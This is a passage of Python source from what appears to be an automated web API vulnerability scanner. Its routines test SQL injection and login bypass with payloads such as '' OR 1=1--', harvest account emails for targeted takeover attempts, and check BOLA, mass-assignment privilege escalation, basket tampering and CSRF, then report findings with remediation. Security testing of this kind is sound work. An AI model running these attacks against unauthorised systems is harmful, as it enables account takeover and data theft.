                "true": "' OR 1=1--",
                "false": "' OR 1=2--",
            }
            results: Dict[str, Tuple[int, str]] = {}
            for label, value in probes.items():
                url = re.sub(r"\{[^}]+\}", quote(value, safe=""), ep.url, count=1)
                status, _, body = await self._req(session, "GET", url,
                                                  headers=self._anon_headers())
                if status in (401, 403) and token_a:
                    status, _, body = await self._req(
                        session, "GET", url,
                        headers={**self._anon_headers(), **self._bearer(token_a)})
                results[label] = (status, body)
            true_status, true_body = results["true"]
            if true_status != 200 or not true_body.strip().startswith(("{", "[")):
                continue
            if results["control"][0] == 200 and results["control"][1] == true_body:
                continue  # catch-all route, not an oracle
            if results["false"][0] == 200 and results["false"][1] == true_body:
                continue  # false condition also returns the record
            if results["control"][0] == 200 and results["false"][0] == 200:
                continue  # every id resolves; no differential
            path = ep.path
            self._add_finding(Finding(
                severity=Severity.CRITICAL, confidence="VERIFIED",
                category="auth_flow",
                title=f"SQLi (path parameter): {path}",
                description=(
                    f"Templated route {path} returns a record for the "
                    f"injected id `' OR 1=1--` (HTTP 200) while a synthetic "
                    f"nonexistent id returns HTTP {results['control'][0]} and "
                    f"the false-condition control `' OR 1=2--` returns HTTP "
                    f"{results['false'][0]}. The path parameter reaches a SQL "
                    "query unsanitized."),
                evidence=(
                    f"control id -> HTTP {results['control'][0]}\n"
                    f"' OR 1=1-- -> HTTP 200 (record returned)\n"
                    f"' OR 1=2-- -> HTTP {results['false'][0]}"),
                url=ep.url,
                remediation="Use parameterized queries for path-parameter lookups; "
                            "never concatenate route values into SQL.",
                metadata={
                    "cwe": "CWE-89", "owasp": "API8:2023 - Security Misconfiguration",
                    "proof": {
                        "validator": "templated_path_sqli_differential",
                        "verified_at": datetime.now(timezone.utc).isoformat(),
                        "request": {"method": "GET", "url": ep.url,
                                    "payload_true": "' OR 1=1--",
                                    "payload_false": "' OR 1=2--"},
                        "response": {"control_status": results["control"][0],
                                     "true_status": 200,
                                     "false_status": results["false"][0]},
                        "observed_delta": "true-condition returns record; "
                                          "control and false-condition do not",
                    },
                    "proof_attached": True,
                },
            ))
            return  # one templated SQLi proof is enough

    def _capture_bypass_session(self, token: str) -> bool:
        """Hand a proven-bypass session to downstream auth lanes.

        Only fills empty slots (operator-supplied sessions win); the
        value itself is never logged or put in finding metadata.
        """
        s = self._settings
        if token.lower().startswith("cookie:"):
            if not getattr(s, "auth_cookie", ""):
                s.auth_cookie = token.split(":", 1)[1].strip()
                return True
        elif token and not getattr(s, "auth_token", ""):
            s.auth_token = token
            return True
        return False

    async def _check_login_sqli(self, session, login: _Endpoint,
                                endpoints=None, token_a: str = "") -> None:
        """Auth-bypass differential on the login endpoint itself.

        Generic true/false shapes first, then targeted comment-bypass
        per observed account email (harvested from a user-collection
        read the target itself answers; never guessed). The payload
        rides in both identity fields: login forms variously key on
        username or email, and a payload only in the unused field
        proves nothing.
        """
        async def attempt(username: str) -> Tuple[int, str, str]:
            # _login_full speaks both shapes: JSON token APIs and
            # classic form logins (302 away + session cookie). The
            # oracle is a captured session (token or cookie), never
            # status/body alone. Status is synthetic: 200 = session
            # issued, 401 = denied, for evidence continuity.
            token, body = await self._login_full(
                session, login, username,
                "Wr-Wrong-" + _secrets.token_hex(4),
                username if "@" in username else
                f"{username}@example.invalid")
            return (200 if token else 401), body, token

        base_status, base_body, base_token = await attempt(
            "webripper-nonexistent-" + _secrets.token_hex(4))
        if base_token:
            return
        for true_payload, false_payload in (
                ("' OR 1=1--", "' OR 1=2--"),
                ("' OR '1'='1'--", "' OR '1'='2'--")):
            t_status, t_body, t_token = await attempt(true_payload)
            if not t_token:
                continue
            f_status, f_body, f_token = await attempt(false_payload)
            if f_token:
                continue
            session_captured = self._capture_bypass_session(t_token)
            self._add_finding(Finding(
                severity=Severity.CRITICAL, confidence="VERIFIED",
                category="auth_flow",
                title=f"SQLi (login auth bypass): {login.path}",
                description=(
                    f"Login at {login.path} issued a token for the injected "
                    f"username `{true_payload}` with a wrong password, while "
                    "a nonexistent user and the false-condition control were "
                    "denied. The login query is injectable."),
                evidence=(
                    f"nonexistent user -> HTTP {base_status} (no token)\n"
                    f"{true_payload} -> HTTP {t_status} (token issued)\n"
                    f"{false_payload} -> HTTP {f_status} (no token)"),
                url=login.url,
                remediation="Use parameterized queries in the login lookup and "
                            "verify the password hash outside SQL.",
                metadata={
                    "cwe": "CWE-89", "owasp": "API2:2023 - Broken Authentication",
                    "proof": {
                        "validator": "login_sqli_auth_bypass",
                        "verified_at": datetime.now(timezone.utc).isoformat(),
                        "request": {"method": "POST", "url": login.url,
                                    "payload_true": true_payload,
                                    "payload_false": false_payload},
                        "response": {"baseline_status": base_status,
                                     "true_status": t_status,
                                     "false_status": f_status},
                        "observed_delta": "token issued only for true-condition payload",
                    },
                    "proof_attached": True,
                    "session_captured": session_captured,
                },
            ))
            break

        # Targeted bypass: observed account emails only. A generic
        # OR-1=1 token proves injectability; a comment-bypass token
        # for a named account proves targeted takeover of that
        # account. Cap attempts/findings; controls per success.
        if not endpoints:
            return
        emails: List[str] = []
        for ep in endpoints:
            segs = [x.lower() for x in ep.path.split("/") if x]
            # GET listing, or REST sibling: user-collection create
            # URL often answers GET as the listing.
            if ep.method not in ("GET", "POST") or "{" in ep.path \
                    or not segs \
                    or segs[-1] not in ("users", "accounts", "members",
                                        "customers"):
                continue
            for headers in ({**self._anon_headers(),
                             **self._bearer(token_a)},
                            self._anon_headers()):
                status, _, body = await self._req(
                    session, "GET", ep.url, headers=headers)
                if status != 200:
                    continue
                for email in re.findall(
                        r"[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}",
                        body or ""):
                    low = email.lower()
                    if low.endswith("@example.invalid") \
                            or "webripper" in low or "wr-canary" in low:
                        continue
                    if email not in emails:
                        emails.append(email)
                if emails:
                    break
            if emails:
                break
        findings = 0
        for email in emails[:8]:
            if findings >= 4:
                break
            t_status, t_body, t_token = await attempt(email + "'--")
            if not t_token:
                continue
            claims = _jwt_claims(t_token)
            claim_email = str(claims.get("email") or "")
            if claim_email and claim_email.lower() != email.lower():
                continue  # token for someone else: not targeted proof
            f_status, f_body, f_token = await attempt(
                email + "' AND '1'='2--")
            if f_token:
                continue
            p_status, p_body, p_token = await attempt(email)
            if p_token:
                continue  # wrong password accepted outright: other lane
            findings += 1
            self._proof_finding(
                title=f"Targeted SQLi login (observed account): {login.path}",
                description=(
                    f"Login at {login.path} issued a token for the "
                    f"observed account {email} when the identity field "
                    "carried a SQL comment terminator and a wrong "
                    "password, while the plain account with a wrong "
                    "password and a false-condition control were "
                    "denied. Any known account can be taken over "
                    "without its password."),
                evidence=(
                    f"{email} wrong password -> HTTP {p_status} "
                    "(no token)\n"
                    f"{email}'-- wrong password -> HTTP {t_status} "
                    "(token issued"
                    + (f", claims email={claim_email}" if claim_email
                       else "") + ")\n"
                    f"{email}' AND '1'='2-- -> HTTP {f_status} "
                    "(no token)"),
                url=login.url,
                remediation="Use parameterized queries in the login "
                            "lookup and verify the password hash "
                            "outside SQL.",
                cwe="CWE-89", check_id="login_sqli_targeted",
                validator="login_sqli_targeted_observed_account",
                request={"method": "POST", "url": login.url,
                         "observed_account": email,
                         "payload": "<observed-email>'--"},
                response={"plain_status": p_status,
                          "bypass_status": t_status,
                          "false_status": f_status,
                          "claims_email_matches": bool(claim_email)},
                delta="token issued only for comment-bypass payload "
                      "naming the observed account",
                severity=Severity.CRITICAL)

    # -- proof 2: object BOLA canary -----------------------------------------
    async def _check_object_bola(self, session, endpoints, ident_a,
                                 token_a: str, token_b: str) -> None:
        collections = [ep for ep in endpoints
                       if ep.method == "POST" and "{" not in ep.path
                       and not _REGISTER_RE.search(ep.path)
                       and not _LOGIN_RE.search(ep.path)]
        templates = [ep for ep in endpoints
                     if ep.method == "GET" and ep.path.count("{") == 1]
        for coll in collections[:6]:
            item_templates = [t for t in templates
                              if t.path.rsplit("/", 1)[0] == coll.path.rstrip("/")]
            if not item_templates:
                continue
            template = item_templates[0]
            canary = "wr-canary-" + _secrets.token_hex(8)
            slug = "wr-obj-" + _secrets.token_hex(5)
            payload: Dict[str, Any] = {}
            title_field = ""
            for name in coll.params:
                low = name.lower()
                if _SECRET_FIELD_RE.search(low):
                    payload[name] = canary
                elif _TITLE_FIELD_RE.search(low):
                    payload[name] = slug
                    title_field = title_field or name
                elif any(k in low for k in ("price", "qty", "quantity", "amount", "count")):
                    payload[name] = 1
                elif "email" in low:
                    payload[name] = "webripper@example.invalid"
                else:
                    payload[name] = "webripper"
            if not payload or canary not in payload.values():
                continue
            status, _, _ = await self._req(
                session, "POST", coll.url,
                headers={**self._anon_headers(), **self._bearer(token_a)},
                json_body=payload)
            if status not in (200, 201, 204):
                continue
            item_url = re.sub(r"\{[^}]+\}", quote(slug, safe=""), template.url, count=1)
            b_status, _, b_body = await self._req(
                session, "GET", item_url,
                headers={**self._anon_headers(), **self._bearer(token_b)})
            if b_status != 200 or canary not in b_body:
                continue
            anon_status, _, anon_body = await self._req(
                session, "GET", item_url, headers=self._anon_headers())
            if canary in anon_body:
                continue  # public object, not BOLA
            owner = (ident_a or {}).get("username", "Identity A")
            self._add_finding(Finding(
                severity=Severity.HIGH, confidence="VERIFIED",
                category="auth_flow",
                title=f"BOLA (object secret readable by non-owner): {template.path}",
                description=(
                    f"Identity A created an object at {coll.path} containing a "
                    f"canary secret; Identity B (a different disposable "
                    f"account) read it back via {template.path} including the "
                    "secret, while anonymous access was denied "
                    f"(HTTP {anon_status}). Object-level authorization is "
                    "missing: any authenticated user can read any object."),
                evidence=(
                    f"POST {coll.path} as A -> HTTP {status} (canary object created)\n"
                    f"GET {template.path} as B -> HTTP 200 (canary secret present)\n"
                    f"GET {template.path} anonymous -> HTTP {anon_status} (no canary)"),
                url=item_url,
                remediation="Authorize object ownership server-side on every "
                            "item read; return 403/404 for non-owners.",
                metadata={
                    "cwe": "CWE-639",
                    "owasp": "API1:2023 - Broken Object Level Authorization",
                    "owner_identity": owner,
                    "proof": {
                        "validator": "bola_canary_object",
                        "verified_at": datetime.now(timezone.utc).isoformat(),
                        "request": {"method": "GET", "url": item_url,
                                    "identity": "Identity B (non-owner)"},
                        "response": {"status": 200, "canary_present": True,
                                     "anonymous_status": anon_status},
                        "observed_delta": "non-owner read returned owner's canary secret; "
                                          "anonymous did not",
                    },
                    "proof_attached": True,
                },
            ))
            return

    # -- proof 3: registration mass assignment --------------------------------
    async def _check_mass_assignment(self, session, register, login, profile,
                                     endpoints, token_a: str) -> None:
        from .business import _privilege_state, _is_privileged
        # Baseline must be non-privileged in every observable channel:
        # profile response (when discovered) and the server-issued
        # JWT claims (many profile endpoints omit role entirely).
        base_state: Dict[str, Any] = {}
        if profile is not None:
            base_status, _, base_body = await self._req(
                session, "GET", profile.url,
                headers={**self._anon_headers(), **self._bearer(token_a)})
            if base_status == 200:
                base_state = _privilege_state(base_body)
        base_claims = _jwt_claims(token_a)
        if _is_privileged(base_state) or _is_privileged(
                {str(k).lower(): v for k, v in base_claims.items()}):
            return  # no clean non-privileged baseline
        if profile is None and not base_claims:
            return  # no channel to verify persistence through
        ident_c = await self._register_isolated(
            register, login, extra=dict(_PRIVILEGE_EXTRA))
        if not ident_c:
            return
        state_c: Dict[str, Any] = {}
        c_status = 0
        if profile is not None:
            c_status, _, c_body = await self._req(
                session, "GET", profile.url,
                headers={**self._anon_headers(),
                         **self._bearer(ident_c["token"])})
            if c_status == 200:
                state_c = _privilege_state(c_body)
        claims_c = {str(k).lower(): v for k, v in
                    (ident_c.get("claims") or {}).items()}
        if not _is_privileged(state_c) and _is_privileged(claims_c):
            # Server-issued token claims are persistence proof even
            # when the profile endpoint never exposes role.
            state_c = {k: v for k, v in claims_c.items()
                       if k in ("role", "is_admin", "isadmin", "admin",
                                "is_staff", "is_superuser")}
            c_status = 200
        if not _is_privileged(state_c):
            return
        elevated = sorted(k for k, v in state_c.items()
                          if v is True or (isinstance(v, str)
                                           and v.lower() in ("admin", "administrator",
                                                             "superuser", "staff")))
        self._add_finding(Finding(
            severity=Severity.CRITICAL, confidence="VERIFIED",
            category="auth_flow",
            title=f"Mass assignment of privilege fields at registration: {register.path}",
            description=(
                f"Registering a disposable account at {register.path} with "
                "client-supplied privilege fields (admin/is_admin/role) "
                f"persisted them: the "
                f"{'profile endpoint ' + profile.path if profile else 'server-issued token claims'} "
                f"reports {elevated} for the new account, while Identity A's "
                "baseline account is not privileged. Self-service privilege "
                "escalation."),
            evidence=(
                f"POST {register.path} with privilege fields -> account created\n"
                f"new account privileged state {state_c}\n"
                f"Identity A baseline -> not privileged"),
            url=register.url,
            remediation="Allowlist bindable registration fields server-side; "
                        "never bind role/admin fields from client input.",
            metadata={
                "cwe": "CWE-915",
                "owasp": "API3:2023 - Broken Object Property Level Authorization",
                "elevated_fields": elevated,
                "proof": {
                    "validator": "registration_mass_assignment",
                    "verified_at": datetime.now(timezone.utc).isoformat(),
                    "request": {"method": "POST", "url": register.url,
                                "extra_fields": sorted(_PRIVILEGE_EXTRA)},
                    "response": {"profile_status": c_status,
                                 "privilege_state": {k: str(v) for k, v in state_c.items()}},
                    "observed_delta": "new account privileged; baseline account not",
                },
                "proof_attached": True,
            },
        ))
        # Retain the disposable privileged account for this lane only:
        # residue cleanup may delete scanner-created objects as this
        # manufactured-admin session, and _cleanup_manufactured_admin
        # removes/inerts the account itself after the other proofs.
        # It is never published to downstream lanes.
        self._manufactured_admin_headers = {
            **self._anon_headers(), **self._bearer(ident_c["token"])}
        self._manufactured_admin_id = ident_c.get("user_id")
        self._manufactured_admin_marker = ident_c.get("username") or \
            ident_c.get("email") or ""


    # -- proof 4: basket/cart BOLA -------------------------------------------
    async def _check_basket_bola(self, session, endpoints,
                                 ident_a, ident_b) -> None:
        cart_a, cart_b = ident_a.get("cart_id"), ident_b.get("cart_id")
        if cart_a is None or cart_b is None or str(cart_a) == str(cart_b):
            return
        template = None
        for ep in endpoints:
            segs = [x.lower() for x in ep.path.split("/") if x]
            if ep.method == "GET" and ep.path.count("{") == 1 and \
                    any(x in ("basket", "cart") for x in segs):
                template = ep
                break
        if template is None:
            return

        def url_for(cid):
            return re.sub(r"\{[^}]+\}", quote(str(cid), safe=""),
                          template.url, count=1)

        def has_basket(body, cid):
            return bool(re.search(
                r'"(?:id|basketId|cartId)"\s*:\s*"?'
                + re.escape(str(cid)) + r'"?(?=[,}])', body or ""))

        own_status, _, own_body = await self._req(
            session, "GET", url_for(cart_a),
            headers={**self._anon_headers(),
                     **self._bearer(ident_a["token"])})
        if own_status != 200 or not has_basket(own_body, cart_a):
            return  # positive control failed; id shape unproven
        cross_status, _, cross_body = await self._req(
            session, "GET", url_for(cart_b),
            headers={**self._anon_headers(),
                     **self._bearer(ident_a["token"])})
        if cross_status != 200 or not has_basket(cross_body, cart_b):
            return
        anon_status, _, anon_body = await self._req(
            session, "GET", url_for(cart_b), headers=self._anon_headers())
        if has_basket(anon_body, cart_b):
            return  # public basket, not BOLA
        fake_id = str(int(cart_b) + 999999) if str(cart_b).isdigit() \
            else str(cart_b) + "-wr-nonexistent"
        fake_status, _, fake_body = await self._req(
            session, "GET", url_for(fake_id),
            headers={**self._anon_headers(),
                     **self._bearer(ident_a["token"])})
        if fake_status == 200 and has_basket(fake_body, cart_b):
            return  # catch-all route echoes a fixed basket
        self._add_finding(Finding(
            severity=Severity.HIGH, confidence="VERIFIED",
            category="auth_flow",
            title=f"Basket BOLA (other user's basket readable): {template.path}",
            description=(
                f"Identity A read identity B's basket via {template.path} "
                "(basket id issued to B at login), while anonymous access "
                f"was denied (HTTP {anon_status}) and a nonexistent basket "
                "id did not return B's basket. Cart object-level "
                "authorization is missing."),
            evidence=(
                f"GET own basket as A -> HTTP 200 (own id present)\n"
                f"GET B's basket as A -> HTTP 200 (B's id present)\n"
                f"GET B's basket anonymous -> HTTP {anon_status}\n"
                f"GET nonexistent basket as A -> HTTP {fake_status}"),
            url=url_for(cart_b),
            remediation="Authorize basket/cart ownership server-side on "
                        "every read; derive the basket from the session, "
                        "not a client-supplied id.",
            metadata={
                "cwe": "CWE-639",
                "owasp": "API1:2023 - Broken Object Level Authorization",
                "proof": {
                    "validator": "basket_bola_differential",
                    "verified_at": datetime.now(timezone.utc).isoformat(),
                    "request": {"method": "GET", "url": template.url,
                                "identity": "Identity A (non-owner)"},
                    "response": {"own_status": own_status,
                                 "cross_status": cross_status,
                                 "anonymous_status": anon_status,
                                 "nonexistent_status": fake_status},
                    "observed_delta": "non-owner read returned other "
                                      "identity's basket; anonymous and "
                                      "nonexistent controls did not",
                },
                "proof_attached": True,
            },
        ))

    # -- proof 4b: cross-owner basket/cart write (parent-id tampering) -------
    async def _check_basket_manipulate(self, session, endpoints,
                                       ident_a, ident_b) -> None:
        """Add an item to identity B's basket while authenticated as A.

        Read-BOLA proves disclosure; this proves write-side object
        authorization is missing on the add-item collection, where
        the parent basket/cart id is client-supplied. Disposable
        item only, deleted after read-back; no checkout/order path
        is touched. A nonexistent-parent control runs first.
        """
        cart_a, cart_b = ident_a.get("cart_id"), ident_b.get("cart_id")
        if cart_a is None or cart_b is None or str(cart_a) == str(cart_b):
            return
        add_ep = delete_template = basket_template = catalog_ep = None
        update_template = None
        for ep in endpoints:
            segs = [x.lower() for x in ep.path.split("/") if x]
            if not segs:
                continue
            if ep.method == "POST" and "{" not in ep.path and \
                    segs[-1] in ("basketitems", "cartitems"):
                add_ep = add_ep or ep
            if ep.method == "DELETE" and ep.path.count("{") == 1 and \
                    any(x in ("basketitems", "cartitems") for x in segs):
                delete_template = delete_template or ep
            if ep.method in ("PUT", "PATCH") and \
                    ep.path.count("{") == 1 and \
                    any(x in ("basketitems", "cartitems") for x in segs):
                update_template = update_template or ep
            if ep.method == "GET" and ep.path.count("{") == 1 and \
                    any(x in ("basket", "cart") for x in segs):
                basket_template = basket_template or ep
            if ep.method == "GET" and "{" not in ep.path and \
                    any(x in _CATALOG_SEGMENTS for x in segs):
                catalog_ep = catalog_ep or ep
        if add_ep is None or basket_template is None or catalog_ep is None:
            return
        auth_a = self._auth_headers(ident_a)
        auth_b = self._auth_headers(ident_b)
        status, _, body = await self._req(
            session, "GET", catalog_ep.url, headers=auth_a)
        items = _record_list(body) if status == 200 else None
        product_id = next((i.get("id") for i in (items or [])
                           if isinstance(i, dict)
                           and i.get("id") is not None), None)
        if product_id is None:
            return  # only observed catalog ids are used

        def basket_url(cid):
            return re.sub(r"\{[^}]+\}", quote(str(cid), safe=""),
                          basket_template.url, count=1)

        async def delete_item(item_id):
            if item_id is None or delete_template is None:
                return 0
            url = re.sub(r"\{[^}]+\}", quote(str(item_id), safe=""),
                         delete_template.url, count=1)
            for headers in (auth_b, auth_a):
                st, _, _ = await self._req(session, "DELETE", url,
                                           headers=headers)
                if st in (200, 201, 204):
                    return st
            return st

        def item_id_of(resp_body):
            try:
                data = json.loads(resp_body or "{}")
            except ValueError:
                return None
            return _find_key_recursive(data, {"id"})

        variants = (("BasketId", "ProductId"), ("basketId", "productId"),
                    ("CartId", "ItemId"), ("cartId", "itemId"))
        # Negative control: nonexistent parent basket.
        fake_id = str(int(cart_b) + 999999) if str(cart_b).isdigit() \
            else str(cart_b) + "-wr-nonexistent"
        fake_status, _, fake_body = await self._req(
            session, "POST", add_ep.url, headers=auth_a,
            json_body={variants[0][0]: fake_id,
                       variants[0][1]: product_id, "quantity": 1})
        if fake_status in (200, 201):
            await delete_item(item_id_of(fake_body))
        for basket_key, product_key in variants:
            st, _, resp = await self._req(
                session, "POST", add_ep.url, headers=auth_a,
                json_body={basket_key: cart_b, product_key: product_id,
                           "quantity": 1})
            if st not in (200, 201):
                continue
            created_id = item_id_of(resp)
            get_status, _, get_body = await self._req(
                session, "GET", basket_url(cart_b), headers=auth_b)
            persisted = False
            if get_status == 200:
                if created_id is not None and re.search(
                        r'"id"\s*:\s*"?' + re.escape(str(created_id))
                        + r'"?(?=[,}])', get_body or ""):
                    persisted = True
                else:
                    try:
                        parsed = json.loads(get_body or "{}")
                    except ValueError:
                        parsed = {}
                    stack = [parsed]
                    while stack and not persisted:
                        cur = stack.pop()
                        if isinstance(cur, dict):
                            vals = {k.lower(): v for k, v in cur.items()}
                            if str(vals.get("basketid",
                                            vals.get("cartid"))) == \
                                    str(cart_b) and str(
                                    vals.get("productid",
                                             vals.get("itemid"))) == \
                                    str(product_id):
                                persisted = True
                            stack.extend(v for v in cur.values()
                                         if isinstance(v, (dict, list)))
                        elif isinstance(cur, list):
                            stack.extend(cur)
            cleanup_status = await delete_item(created_id)
            if not persisted:
                continue
            self._proof_finding(
                title=f"Basket manipulation (cross-owner add-item): "
                      f"{add_ep.path}",
                description=(
                    f"Identity A added a catalog item to identity B's "
                    f"basket via POST {add_ep.path} by supplying B's "
                    f"basket id in the {basket_key} field; the item "
                    "was present in B's basket read-back and was "
                    f"deleted afterwards (cleanup HTTP "
                    f"{cleanup_status}). Add-item does not authorize "
                    "basket ownership. No checkout was performed."),
                evidence=(
                    f"POST {add_ep.path} as A, {basket_key}=nonexistent "
                    f"-> HTTP {fake_status}\n"
                    f"POST {add_ep.path} as A, {basket_key}=B's basket "
                    f"-> HTTP {st}\n"
                    f"GET B's basket as B -> HTTP {get_status} "
                    "(planted item present)\n"
                    f"DELETE planted item -> HTTP {cleanup_status}"),
                url=add_ep.url,
                remediation="Derive the basket from the authenticated "
                            "session server-side; reject client-supplied "
                            "parent ids that are not owned by the caller.",
                cwe="CWE-639", check_id="basket_manipulate_cross_owner",
                validator="basket_cross_owner_write_readback",
                request={"method": "POST", "url": add_ep.url,
                         "identity": "Identity A (non-owner)",
                         "parent_field": basket_key},
                response={"fake_parent_status": fake_status,
                          "cross_status": st,
                          "readback_status": get_status,
                          "cleanup_status": cleanup_status},
                delta="non-owner write persisted in other identity's "
                      "basket; item deleted after proof")
            return

        # Phase 2: create may validate the parent basket while the
        # item-update path does not authorize ownership at all.
        # B plants a disposable item in its own basket; A updates
        # its quantity; read-back, restore, delete. REST sibling
        # inference: a discovered item DELETE template implies the
        # item PUT template at the same URL when discovery missed it.
        if update_template is None and delete_template is not None:
            update_template = _Endpoint("PUT", delete_template.url, [])
        if update_template is None:
            return
        own_status, _, own_body = await self._req(
            session, "POST", add_ep.url, headers=auth_b,
            json_body={variants[0][0]: cart_b,
                       variants[0][1]: product_id, "quantity": 1})
        if own_status not in (200, 201):
            return
        planted_id = item_id_of(own_body)
        if planted_id is None:
            return
        item_url = re.sub(r"\{[^}]+\}",
                          quote(str(planted_id), safe=""),
                          update_template.url, count=1)
        fake_url = re.sub(r"\{[^}]+\}", quote(fake_id, safe=""),
                          update_template.url, count=1)
        fake_put_status, _, _ = await self._req(
            session, update_template.method, fake_url, headers=auth_a,
            json_body={"quantity": 3})
        put_status, _, put_body = await self._req(
            session, update_template.method, item_url, headers=auth_a,
            json_body={"quantity": 3})
        get_status, _, get_body = await self._req(
            session, "GET", basket_url(cart_b), headers=auth_b)
        persisted = put_status in (200, 201, 204) and (
            '"quantity":3' in (put_body or "").replace(" ", "")
            or '"quantity":3' in (get_body or "").replace(" ", ""))
        # Restore original quantity as owner, then delete the item.
        restore_status, _, _ = await self._req(
            session, update_template.method, item_url, headers=auth_b,
            json_body={"quantity": 1})
        cleanup_status = await delete_item(planted_id)
        if persisted:
            self._proof_finding(
                title=f"Basket manipulation (cross-owner item update): "
                      f"{update_template.path}",
                description=(
                    f"Identity A updated the quantity of a disposable "
                    f"item in identity B's basket via "
                    f"{update_template.method} {update_template.path}; "
                    "the change persisted in B's basket read-back. "
                    "Item update does not authorize basket ownership "
                    "(create-side parent validation does not cover it). "
                    f"Quantity was restored (HTTP {restore_status}) and "
                    f"the item deleted (HTTP {cleanup_status}). No "
                    "checkout was performed."),
                evidence=(
                    f"POST {add_ep.path} as B (own basket) -> HTTP "
                    f"{own_status}\n"
                    f"{update_template.method} nonexistent item as A -> "
                    f"HTTP {fake_put_status}\n"
                    f"{update_template.method} B's item quantity=3 as A "
                    f"-> HTTP {put_status}\n"
                    f"GET B's basket as B -> HTTP {get_status} "
                    "(quantity 3 present)\n"
                    f"restore quantity=1 -> HTTP {restore_status}; "
                    f"DELETE item -> HTTP {cleanup_status}"),
                url=item_url,
                remediation="Authorize basket-item ownership server-side "
                            "on every update/delete; derive the basket "
                            "from the session, not a client-supplied id.",
                cwe="CWE-639", check_id="basket_manipulate_cross_owner",
                validator="basket_cross_owner_update_readback",
                request={"method": update_template.method,
                         "url": update_template.url,
                         "identity": "Identity A (non-owner)"},
                response={"own_create_status": own_status,
                          "fake_item_status": fake_put_status,
                          "cross_update_status": put_status,
                          "readback_status": get_status,
                          "restore_status": restore_status,
                          "cleanup_status": cleanup_status},
                delta="non-owner quantity update persisted in other "
                      "identity's basket; restored and deleted")

        # Phase 3: parent reassignment (mass assignment). A plants a
        # disposable item in its OWN basket, then updates the item's
        # parent-basket field to B's basket id. Create-side parent
        # validation and quantity-update authorization do not cover
        # a client-supplied parent field on update. A nonexistent
        # parent control runs first; the finding is only claimed
        # when the item persists in B's basket read-back.
        own_status, _, own_body = await self._req(
            session, "POST", add_ep.url, headers=auth_a,
            json_body={variants[0][0]: cart_a,
                       variants[0][1]: product_id, "quantity": 1})
        if own_status not in (200, 201):
            return
        own_item_id = item_id_of(own_body)
        if own_item_id is None:
            return
        own_item_url = re.sub(r"\{[^}]+\}",
                              quote(str(own_item_id), safe=""),
                              update_template.url, count=1)
        fake_status, _, _ = await self._req(
            session, update_template.method, own_item_url,
            headers=auth_a,
            json_body={variants[0][0]: fake_id, "quantity": 1})
        move_status, _, move_body = await self._req(
            session, update_template.method, own_item_url,
            headers=auth_a,
            json_body={variants[0][0]: cart_b, "quantity": 1})
        get_status, _, get_body = await self._req(
            session, "GET", basket_url(cart_b), headers=auth_b)
        moved = False
        if get_status == 200:
            try:
                parsed = json.loads(get_body or "{}")
            except ValueError:
                parsed = {}
            stack = [parsed]
            while stack and not moved:
                cur = stack.pop()
                if isinstance(cur, dict):
                    vals = {k.lower(): v for k, v in cur.items()}
                    if str(vals.get("id")) == str(own_item_id) and \
                            str(vals.get("basketid",
                                         vals.get("cartid"))) == \
                            str(cart_b):
                        moved = True
                    stack.extend(v for v in cur.values()
                                 if isinstance(v, (dict, list)))
                elif isinstance(cur, list):
                    stack.extend(cur)
        cleanup_status = await delete_item(own_item_id)
        if not moved:
            return
        self._proof_finding(
            title=f"Basket item reassignment to another user's "
                  f"basket: {update_template.path}",
            description=(
                f"Identity A moved a disposable item from its own "
                f"basket into identity B's basket by supplying B's "
                f"basket id in the {variants[0][0]} field of "
                f"{update_template.method} {update_template.path}; "
                "the item was present in B's basket read-back and "
                f"was deleted afterwards (cleanup HTTP "
                f"{cleanup_status}). The item-update path does not "
                "authorize the client-supplied parent basket. No "
                "checkout was performed."),
            evidence=(
                f"POST {add_ep.path} as A (own basket) -> HTTP "
                f"{own_status}\n"
                f"{update_template.method} item {variants[0][0]}="
                f"nonexistent as A -> HTTP {fake_status}\n"
                f"{update_template.method} item {variants[0][0]}="
                f"B's basket as A -> HTTP {move_status}\n"
                f"GET B's basket as B -> HTTP {get_status} "
                "(moved item present)\n"
                f"DELETE moved item -> HTTP {cleanup_status}"),
            url=own_item_url,
            remediation="Ignore or authorize client-supplied parent "
                        "ids on item update; derive the basket from "
                        "the authenticated session server-side.",
            cwe="CWE-639", check_id="basket_item_reassignment",
            validator="basket_reassignment_readback",
            request={"method": update_template.method,
                     "url": update_template.url,
                     "identity": "Identity A (non-owner of target "
                                 "basket)",
                     "parent_field": variants[0][0]},
            response={"own_create_status": own_status,
                      "fake_parent_status": fake_status,
                      "move_status": move_status,
                      "readback_status": get_status,
                      "cleanup_status": cleanup_status},
            delta="own item persisted in other identity's basket "
                  "after parent-field reassignment; deleted")

    # -- proof: profile form CSRF -------------------------------------
    async def _check_profile_csrf(self, session, endpoints,
                                  ident_a) -> None:
        """Cookie-authenticated profile form accepted cross-origin.

        A disposable identity's username is changed via a form POST
        carrying only the session cookie, a cross-origin Referer/
        Origin and no CSRF token; read-back must show the canary,
        then the original username is restored same-origin.
        """
        profile_url = None
        for ep in endpoints:
            if ep.path.rstrip("/").lower().endswith("/profile"):
                profile_url = ep.url
                break
        if profile_url is None:
            target = self._get_target_url() or ""
            parsed = urlparse(target)
            if not parsed.netloc:
                return
            profile_url = f"{parsed.scheme}://{parsed.netloc}/profile"
        token = ident_a.get("token") or ""
        if token.lower().startswith("cookie:"):
            cookie = token.split(":", 1)[1].strip()
        elif token:
            cookie = f"token={token}"
        else:
            return
        base_headers = {**self._anon_headers(), "Cookie": cookie}
        claims = ident_a.get("claims") or {}
        original = ""
        if isinstance(claims.get("data"), dict):
            original = str(claims["data"].get("username") or "")
        canary = "wr-csrf-" + _secrets.token_hex(6)
        pre_status, _, pre_body = await self._req(
            session, "GET", profile_url, headers=base_headers)
        if canary in (pre_body or ""):
            return
        cross = {**base_headers,
                 "Referer": "https://example.invalid/",
                 "Origin": "https://example.invalid"}
        post_status, _, _ = await self._req(
            session, "POST", profile_url, headers=cross,
            form_body={"username": canary})
        get_status, _, get_body = await self._req(
            session, "GET", profile_url, headers=base_headers)
        persisted = get_status == 200 and canary in (get_body or "")
        restore_status = 0
        if persisted:
            restore_status, _, _ = await self._req(
                session, "POST", profile_url, headers=base_headers,
                form_body={"username": original})
        if not persisted:
            return
        self._proof_finding(
            title=f"CSRF: profile form accepts cross-origin POST "
                  f"without token: {urlparse(profile_url).path}",
            description=(
                "A form POST to the profile endpoint carrying only "
                "the disposable identity's session cookie, a "
                "cross-origin Referer/Origin and no CSRF token "
                "changed the account username; the canary username "
                "was present in the profile read-back and the "
                f"original username was restored (HTTP "
                f"{restore_status})."),
            evidence=(
